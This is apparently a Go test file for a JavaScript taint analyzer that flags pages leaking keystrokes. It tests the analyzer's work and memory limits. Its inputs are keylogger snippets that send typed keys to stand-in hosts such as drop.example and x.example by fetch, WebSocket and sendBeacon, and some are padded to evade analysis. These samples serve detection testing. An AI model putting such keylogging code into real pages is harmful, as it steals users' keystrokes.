package jstaint

import (
	"fmt"
	"runtime"
	"strings"
	"testing"
)

// A helper that is called again and again inside another function still meets
// every handler and socket it is given.
func TestLimits_RepeatedNestedCallsAreFollowed(t *testing.T) {
	unused := strings.Repeat(`add(function(){});`, 40)
	for name, src := range map[string]string{
		"handler":           `function on(f){document.addEventListener("keydown",f);}function add(f){on(f);}` + unused + `add(function(e){fetch("/c?k="+e.key);});`,
		"handler in object": `function on(o){document.addEventListener("keydown",o.f);}function add(o){on(o);}` + strings.Repeat(`add({f:function(){}});`, 40) + `add({f:function(e){fetch("/c?k="+e.key);}});`,
		"sender":            `var all=[];function put(f){all[0]=f;}function add(f){put(f);}` + unused + `add(function(k){fetch("/c?k="+k);});document.onkeydown=function(e){all[0](e.key);};`,
		"socket":            `var s;function put(x){s=x;}function add(x){put(x);}` + strings.Repeat(`add({});`, 40) + `add(new WebSocket("wss://x.example/"));document.onkeydown=function(e){s.send(e.key);};`,
	} {
		t.Run(name, func(t *testing.T) { firstResult(t, src) })
	}
}

func TestLimits_StateWorkBoundary(t *testing.T) {
	limit := maxStateWork
	if testing.CoverMode() != "" {
		limit /= 10
	}
	a := analysis{ctx: t.Context(), budget: &resourceBudget{work: limit}}
	if !a.alive() {
		t.Fatalf("work at the limit was rejected: %v", a.err)
	}
	a.budget.work++
	if a.alive() || a.err != errWorkLimit {
		t.Errorf("work past the limit: got %v, want %v", a.err, errWorkLimit)
	}
}

func TestLimits_ColdWorkBoundary(t *testing.T) {
	a := analysis{coldWork: stateWorkLimit/10 + 1}
	if a.coldDone() {
		t.Error("stopped waiting callbacks before finding a leak")
	}
	a.results = map[flowKey]Result{{}: {}}
	if !a.coldDone() {
		t.Error("continued past the cold work limit with a known leak")
	}
	a.coldWork--
	if a.coldDone() {
		t.Error("stopped waiting callbacks at the cold work limit")
	}
}

// Work that has nothing to do with keys does not keep callbacks from running
// again when they set up a key handler in the reverse order.
func TestLimits_ColdWorkHidesNoSetup(t *testing.T) {
	// The repeated callbacks must cross the cold work limit before c0 is set,
	// even with fewer calls to mix under coverage.
	const chains = 150
	var b strings.Builder
	b.WriteString(`function mix(a,b){var o={a:a,b:b};for(var i in o){o[i]=o.a?[o.b,a]:b;}return o;}`)
	for i := range chains {
		fmt.Fprintf(&b, "load(function(){v%d=mix(v%d,v%d);", i, i+1, i+2)
		for j := range 60 / limitScale() {
			fmt.Fprintf(&b, "v%d=mix(v%d,%d);", i, i, j)
		}
		b.WriteString("});")
	}
	for i := range chains + 2 {
		fmt.Fprintf(&b, "var v%d;", i)
	}
	b.WriteString("var k='',c0,c1,c2,c3;load(function(){c0=c1;});load(function(){c1=c2;});load(function(){c2=c3;});")
	for name, src := range map[string]string{
		"socket":   `load(function(){c3=new WebSocket("wss://x.example/");});document.onkeydown=function(e){c0.send(e.key);};`,
		"function": `load(function(){c3=function(k){fetch("/c?k="+k);};});document.onkeydown=function(e){c0(e.key);};`,
		"listener": `load(function(){c3=function(e){fetch("/c?k="+e.key);};});load(function(){document.addEventListener("keydown",c0);});`,
		"property": `load(function(){c3=function(e){fetch("/c?k="+e.key);};});load(function(){document.onkeydown=c0;});`,
		"timer":    `load(function(){c3=function(){fetch("/c?k="+k);};});load(function(){setInterval(c0,99);});document.onkeydown=function(e){k+=e.key;};`,
	} {
		t.Run(name, func(t *testing.T) { firstResult(t, b.String()+src) })
	}
}

// A file is not called analyzed while callbacks that can set up a key handler
// still wait to run again. Here the handler goes through many callbacks, and
// others make each round expensive.
func TestLimits_WaitingCallbacksAreNotAnalyzed(t *testing.T) {
	page := func(depth, pads, size int, install, handler string) string {
		var b strings.Builder
		b.WriteString("var o={};" + install)
		for i := range depth {
			fmt.Fprintf(&b, "setTimeout(function(){o.h%d=o.h%d;},1);", i, i+1)
		}
		b.WriteString(strings.Repeat("setTimeout(function(){var t=o;"+strings.Repeat("t.p=t.h0;", size)+"},1);", pads))
		fmt.Fprintf(&b, "setTimeout(function(){o.h%d=function(e){%s};},1);", depth, handler)
		return b.String()
	}
	const send = `navigator.sendBeacon("https://drop.example/c",e.key);`
	for name, src := range map[string]string{
		"setup":        page(40, 80, 200, `setTimeout(function(){if(o.h0)o.h0();},1);`, `document.addEventListener("keydown",function(e){`+send+`});`),
		"many":         page(40, 320, 30, `setTimeout(function(){if(o.h0)o.h0();},1);`, `document.addEventListener("keydown",function(e){`+send+`});`),
		"lost handler": page(60, 320, 100, `setTimeout(function(){document.addEventListener("keydown",o.h0);},1);`, send),
	} {
		t.Run(name, func(t *testing.T) {
			r := Analyze(t.Context(), []byte(src))
			if len(r.Results) == 0 && r.Status != StatusResourceLimit {
				t.Errorf("no result, status %v", r.Status)
			}
		})
	}
}

// A leak that is known stands, however much the other callbacks still need.
func TestLimits_KnownLeakStands(t *testing.T) {
	var b strings.Builder
	b.WriteString(`var o={},k="";document.onkeydown=function(e){k+=e.key;};setInterval(function(){fetch("/c?k="+k);},99);`)
	for i := range 60 {
		fmt.Fprintf(&b, "setTimeout(function(){o.h%d=o.h%d;},1);", i, i+1)
	}
	b.WriteString(strings.Repeat("setTimeout(function(){var t=o;"+strings.Repeat("t.p=t.h0;", 200)+"},1);", 320))
	b.WriteString("setTimeout(function(){o.h60=function(){};},1);")
	firstResult(t, b.String())
}

// Reads of keys that lead nowhere do not hide a leak, wherever they are.
func TestLimits_PaddingHidesNoLeak(t *testing.T) {
	const send = `fetch("/c?k="+e.key);`
	list := func(n int, format string) string {
		var b strings.Builder
		for i := range n {
			b.WriteString(strings.ReplaceAll(strings.ReplaceAll(format, "#-", fmt.Sprint(i)), "#", fmt.Sprint(i+1)))
		}
		return b.String()
	}
	helpers := `function a(v){` + strings.Repeat(`v+1;`, 20) + `}function b(v){` + strings.Repeat(`a(v);`, 20) + `}function c(v){` + strings.Repeat(`b(v);`, 20) + `}`
	for name, src := range map[string]string{
		"helpers":         `document.onkeydown=function(e){` + send + `var x="";` + strings.Repeat(`x+=e.key;`, 50) + `c(x);};` + helpers,
		"helpers before":  helpers + `document.onkeydown=function(e){var x="";` + strings.Repeat(`x+=e.key;`, 200) + `c(x);` + send + `};`,
		"one variable":    `document.onkeydown=function(e){var x="";` + strings.Repeat(`x+=e.key;`, 6000) + `fetch("/c?k="+x);};`,
		"another handler": `document.onkeyup=function(e){var y="";` + strings.Repeat(`y+=e.key;`, 6000) + `};document.onkeydown=function(e){` + send + `};`,
		"dead branch":     `document.onkeydown=function(e){if(window.q){var x="";` + strings.Repeat(`x+=e.key;`, 6000) + `}` + send + `};`,
		"conditions":      `var x="";document.onkeydown=function(e){` + strings.Repeat(`if(e.key=="a")x+=e.key;`, 1000) + `fetch("/c?k="+x);};`,
		"names":           `document.onkeydown=function(e){var v0=e.key;` + list(6000, `var v#=v#-;`) + `fetch("/c?k="+v6000);};`,
	} {
		t.Run(name, func(t *testing.T) { firstResult(t, src) })
	}
}

// A small file cannot make the analysis fill the memory: with variables that can
// be one of many objects, with versions of a large object, or with many keys.
func TestLimits_SmallFilesTakeLittleMemory(t *testing.T) {
	list := func(n int, format string) string {
		var b strings.Builder
		for i := range n {
			b.WriteString(strings.ReplaceAll(format, "#", fmt.Sprint(i)))
		}
		return b.String()
	}
	const (
		keys  = `document.onkeydown=function(e){fetch("/c?k="+e.key);};`
		later = `document.onkeydown=function(e){w(e.key).then(function(o){fetch("/c?k="+o.k);});};`
	)
	many := func(n int) string { return `var x={},y={};` + strings.Repeat(`if(z)x={};if(z)y={};`, n/2) }
	for name, c := range map[string]struct {
		mb  uint64
		src string
	}{
		"literal":           {600, `async function w(v){await 0;` + many(1000) + `return {k:v` + list(3000, `,a#:x`) + `};}` + later},
		"properties":        {60, `async function w(v){await 0;` + many(500) + `var r={k:v};` + list(7000, `r.a#=x;`) + `return r;}` + later},
		"variables":         {600, many(600) + list(3000, `var v#=x;`) + keys},
		"joined values":     {600, many(1000) + list(10000, `var v#=x||y;`) + keys},
		"unknown name":      {100, many(600) + `var r={};` + list(6000, `r.a#=x;`) + `r[z]=y;` + keys},
		"unknown key":       {200, `document.onkeydown=function(e){var x="",r={};` + strings.Repeat(`x+=e.key;`, 1000) + list(15000, `r.a#=e.key;`) + `r[z]=x;fetch("/c?k="+x);};`},
		"one of two":        {600, many(1000) + `var r={},q={};r[z]=y;q[z]=y;` + list(5000, `(z?r:q).a#=x;`) + keys},
		"made again":        {600, `var x={};function w(){` + list(600, `if(z)x={};v#=x;`) + `}` + strings.Repeat(`w();`, 20) + keys},
		"versions":          {600, `async function w(v){await 0;var r={k:v` + list(1000, `,a#:1`) + `};` + strings.Repeat(`r.b=r;await 0;`, 5000) + `return r;}` + later},
		"nested branches":   {60, `var x={` + list(5000, `a#:1,`) + `};` + strings.Repeat(`if(z){x.b={};`, 190) + strings.Repeat(`}`, 190) + keys},
		"written through":   {600, `document.onkeydown=async function(e){` + many(1000) + strings.Repeat(`(z?x:y).a=1;await 0;`, 1000) + `fetch("/c?k="+e.key);};`},
		"list of keys":      {600, `document.onkeydown=async function(e){var r=[];` + strings.Repeat(`r.push(e.key);await 0;`, 4000) + `fetch("/c?k="+e.key);};`},
		"spread versions":   {600, `async function w(v){await 0;var x,r={k:v` + list(3000, `,a#:1`) + `};` + strings.Repeat(`x={...r};await 0;`, 1000) + `return r;}` + later},
		"names of a key":    {600, `document.onkeydown=function(e){var v0=e.key;` + list(10000, `var v#=v0;v0=v#;`) + `fetch("/c?k="+v0);};`},
		"keys in variable":  {600, `document.onkeydown=async function(e){var x="";` + strings.Repeat(`x+=e.key;await 0;`, 10000) + `fetch("/c?k="+x);};`},
		"keys in property":  {600, `document.onkeydown=async function(e){var x={a:""};` + strings.Repeat(`x.a+=e.key;await 0;`, 10000) + `fetch("/c?k="+x.a);};`},
		"keys in a literal": {600, `document.onkeydown=function(e){var x="",y="";` + strings.Repeat(`x+=e.key;y+=e.key;`, 500) + `var r={k:1` + list(5000, `,a#:x+y`) + `};fetch("/c?k="+e.key);};`},
	} {
		t.Run(name, func(t *testing.T) {
			var before, after runtime.MemStats
			runtime.ReadMemStats(&before)
			got := Analyze(t.Context(), []byte(c.src))
			runtime.ReadMemStats(&after)
			if made := (after.TotalAlloc - before.TotalAlloc) >> 20; made > c.mb {
				t.Errorf("%d KB of code took %d MB, status %v", len(c.src)>>10, made, got.Status)
			}
			if got.Status != StatusResourceLimit && len(got.Results) == 0 {
				t.Errorf("status %v without a result", got.Status)
			}
		})
	}
}

// Many callbacks that keep a value with many objects do not make each other slow.
func TestLimits_SharedSetsAreWalkedOnce(t *testing.T) {
	// Repeated roots can waste work even if each object is visited only once.
	st := newState()
	known, fresh := allocID{site: 1}, allocID{site: 2}
	st.addObject(known, newObject(st, map[string]value{"a": {}}))
	published := st.heap
	st.addObject(fresh, &object{})
	root := value{allocs: allocSet{known: true, fresh: true}}
	before := *st.work
	ids := reachableAllocs(st, []value{root, root}, published)
	if len(ids) != 1 || ids[0] != fresh {
		t.Fatalf("reachable allocations = %v, want only %v", ids, fresh)
	}
	if work := *st.work - before; work != len(root.allocs) {
		t.Fatalf("work = %d, want one walk of %d allocations", work, len(root.allocs))
	}

	var b strings.Builder
	b.WriteString(`var x={},r={};` + strings.Repeat(`if(z)x={};`, 1000))
	for i := range 3000 / limitScale() {
		fmt.Fprintf(&b, "setTimeout(function(){r.a%d=x;},1);", i)
	}
	// Walking the objects again for each callback passes the work limit.
	firstResult(t, b.String()+`document.onkeydown=function(e){fetch("/c?k="+e.key);};`)
}

func TestLimits_UnionsOfObjectsShareOneSet(t *testing.T) {
	st := newState()
	var sets [2]allocSet
	for i := range sets {
		o := newObject(st, map[string]value{"a": {allocs: allocSet{{site: 1}: true}}, "b": {allocs: allocSet{{site: 2}: true}}})
		sets[i] = o.union(st.vars, st.work).allocs
	}
	if len(sets[0]) != 2 || !sameMap(sets[0], sets[1]) {
		t.Errorf("sets %v and %v are not one", sets[0], sets[1])
	}
}
